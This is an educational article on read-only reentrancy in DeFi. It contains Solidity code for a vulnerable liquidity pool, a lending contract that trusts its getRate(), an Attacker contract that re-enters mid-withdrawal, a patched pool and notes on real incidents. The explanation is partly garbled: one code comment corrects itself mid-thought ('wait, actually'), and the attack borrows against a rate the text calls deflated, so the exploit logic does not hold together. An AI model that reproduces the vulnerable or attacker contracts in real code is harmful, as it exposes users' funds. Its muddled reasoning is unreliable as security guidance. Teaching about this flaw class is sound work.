# Read-Only Reentrancy

Read-only reentrancy is a variant of reentrancy that exploits `view` functions during an ongoing state modification. Unlike classic reentrancy where the attacker re-enters a state-changing function, read-only reentrancy occurs when a protocol reads state from another contract (e.g., a price or balance query) while that contract is in a mid-execution, inconsistent state. Because the callback targets a `view` function, typical reentrancy guards (which protect state-changing functions) do not prevent it.

This attack is particularly dangerous in composable DeFi, where Protocol B reads a value from Protocol A (e.g., an LP token price), and an attacker can trigger a callback from Protocol A mid-transaction to interact with Protocol B while Protocol A's state is stale or inconsistent.

## Example

Consider a lending protocol that prices collateral by querying a liquidity pool's `getRate()`. An attacker can deposit into the pool, trigger a withdrawal that invokes a callback (e.g., via ETH transfer or token hook), and during that callback interact with the lending protocol -- which reads an inflated rate from the pool because the pool's balances have not yet been fully updated.

### Vulnerable Pool Contract

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/security/ReentrancyGuard.sol";

/// @notice A simplified liquidity pool vulnerable to read-only reentrancy.
/// The reentrancy guard protects deposit/withdraw from classic reentrancy,
/// but getRate() is a view function and is NOT protected.
contract VulnerablePool is ReentrancyGuard {
    mapping(address => uint256) public balances;
    uint256 public totalDeposited;
    uint256 public totalShares;

    function deposit() external payable nonReentrant {
        uint256 shares = msg.value; // simplified 1:1
        balances[msg.sender] += shares;
        totalShares += shares;
        totalDeposited += msg.value;
    }

    function withdraw(uint256 shares) external nonReentrant {
        require(balances[msg.sender] >= shares, "Insufficient balance");

        uint256 amountToSend = (shares * totalDeposited) / totalShares;

        // State partially updated: totalDeposited reduced, but totalShares NOT YET reduced
        totalDeposited -= amountToSend;
        balances[msg.sender] -= shares;

        // External call happens BEFORE totalShares is updated
        (bool sent, ) = msg.sender.call{value: amountToSend}("");
        require(sent, "Transfer failed");

        // totalShares updated AFTER the external call
        totalShares -= shares;
    }

    /// @notice This view function can be called by other protocols to get the rate.
    /// During withdraw(), between the ETH transfer and the totalShares update,
    /// this returns an INFLATED rate because totalDeposited was reduced but
    /// totalShares has not been reduced yet -- wait, actually in this case
    /// totalDeposited was reduced first, so the rate is DEFLATED on that axis.
    /// Let's restructure: the classic pattern is removing ETH but not shares.
    function getRate() external view returns (uint256) {
        if (totalShares == 0) return 1e18;
        return (address(this).balance * 1e18) / totalShares;
    }
}
```

A more realistic vulnerable pattern where the pool sends ETH before updating internal accounting:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/security/ReentrancyGuard.sol";

contract VulnerablePool is ReentrancyGuard {
    mapping(address => uint256) public shares;
    uint256 public totalShares;

    function deposit() external payable nonReentrant {
        uint256 newShares = msg.value; // simplified
        shares[msg.sender] += newShares;
        totalShares += newShares;
    }

    function withdraw(uint256 shareAmount) external nonReentrant {
        require(shares[msg.sender] >= shareAmount, "Insufficient");

        uint256 ethAmount = (shareAmount * address(this).balance) / totalShares;

        // ETH leaves the contract, but shares/totalShares not yet updated
        (bool sent, ) = msg.sender.call{value: ethAmount}("");
        require(sent, "Failed");

        // Shares updated AFTER external call
        shares[msg.sender] -= shareAmount;
        totalShares -= shareAmount;
    }

    /// @notice During withdraw(), after ETH is sent but before shares are burned,
    /// address(this).balance is reduced but totalShares is NOT.
    /// This means getRate() returns a DEFLATED value.
    /// An attacker could exploit this to, e.g., liquidate positions on a lending
    /// protocol that uses this rate, or buy discounted assets.
    function getRate() external view returns (uint256) {
        if (totalShares == 0) return 1e18;
        return (address(this).balance * 1e18) / totalShares;
    }
}

/// @notice A lending protocol that trusts the pool's getRate()
contract VulnerableLending {
    VulnerablePool public pool;
    mapping(address => uint256) public collateral; // in pool share terms
    mapping(address => uint256) public debt;

    constructor(address _pool) {
        pool = VulnerablePool(_pool);
    }

    function borrow(uint256 amount) external {
        uint256 rate = pool.getRate();
        uint256 collateralValue = collateral[msg.sender] * rate / 1e18;
        require(collateralValue >= debt[msg.sender] + amount, "Undercollateralized");
        debt[msg.sender] += amount;
        // transfer tokens...
    }
}

/// @notice Attacker contract
contract Attacker {
    VulnerablePool public pool;
    VulnerableLending public lending;

    constructor(address _pool, address _lending) {
        pool = VulnerablePool(_pool);
        lending = VulnerableLending(_lending);
    }

    function attack() external payable {
        // 1. Deposit into pool to get shares
        pool.deposit{value: msg.value}();
        // 2. Withdraw -- during the callback, getRate() is stale
        pool.withdraw(msg.value);
    }

    receive() external payable {
        // 3. During the pool's withdraw, re-enter the lending protocol
        // The pool's getRate() now returns a manipulated value
        // Exploit the lending protocol here (e.g., borrow at wrong collateral ratio)
        lending.borrow(1000);
    }
}
```

## Preventative Techniques

1. **Add reentrancy guards to view functions used by external protocols** -- or, more practically, expose a "locked" state that other protocols can check:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract SafePool {
    mapping(address => uint256) public shares;
    uint256 public totalShares;
    bool private _locked;

    modifier nonReentrant() {
        require(!_locked, "Reentrant call");
        _locked = true;
        _;
        _locked = false;
    }

    /// @notice Other protocols should call this to verify the pool
    /// is not mid-execution before trusting getRate().
    modifier noReadReentrancy() {
        require(!_locked, "Pool is mid-execution");
        _;
    }

    function deposit() external payable nonReentrant {
        uint256 newShares = msg.value;
        shares[msg.sender] += newShares;
        totalShares += newShares;
    }

    function withdraw(uint256 shareAmount) external nonReentrant {
        require(shares[msg.sender] >= shareAmount, "Insufficient");

        uint256 ethAmount = (shareAmount * address(this).balance) / totalShares;

        // Update state BEFORE external call (checks-effects-interactions)
        shares[msg.sender] -= shareAmount;
        totalShares -= shareAmount;

        (bool sent, ) = msg.sender.call{value: ethAmount}("");
        require(sent, "Failed");
    }

    /// @notice Protected view function -- reverts if pool is mid-transaction
    function getRate() external view noReadReentrancy returns (uint256) {
        if (totalShares == 0) return 1e18;
        return (address(this).balance * 1e18) / totalShares;
    }
}
```

2. **Follow checks-effects-interactions strictly**: update all internal accounting (shares, totalShares) before making any external calls.

3. **Consumer-side protection**: protocols that read external rates should either use TWAPs/oracles with time delays, or verify the source contract is not locked mid-execution.

## Real-World Incidents

- **Curve Finance / Multiple Protocols (2023)**: Several protocols that read Curve pool virtual prices were exploited because Curve's `get_virtual_price()` could be read mid-transaction during `remove_liquidity()`, returning a stale value. This led to exploits across multiple lending protocols.
- **Sentiment Protocol (April 2023)**: Lost ~$1M due to read-only reentrancy via Balancer pool callbacks. The attacker manipulated the rate returned by Balancer's `getRate()` by triggering a callback during a Balancer pool exit.

#

- [ChainSecurity: Read-Only Reentrancy](https://chainsecurity.com/curve-lp-oracle-manipulation-post-mortem/)
- [Balancer Read-Only Reentrancy Disclosure](https://forum.balancer.fi/t/reentrancy-vulnerability-scope-expanded/4345)
- [OpenZeppelin: Read-Only Reentrancy](https://blog.openzeppelin.com/read-only-reentrancy)
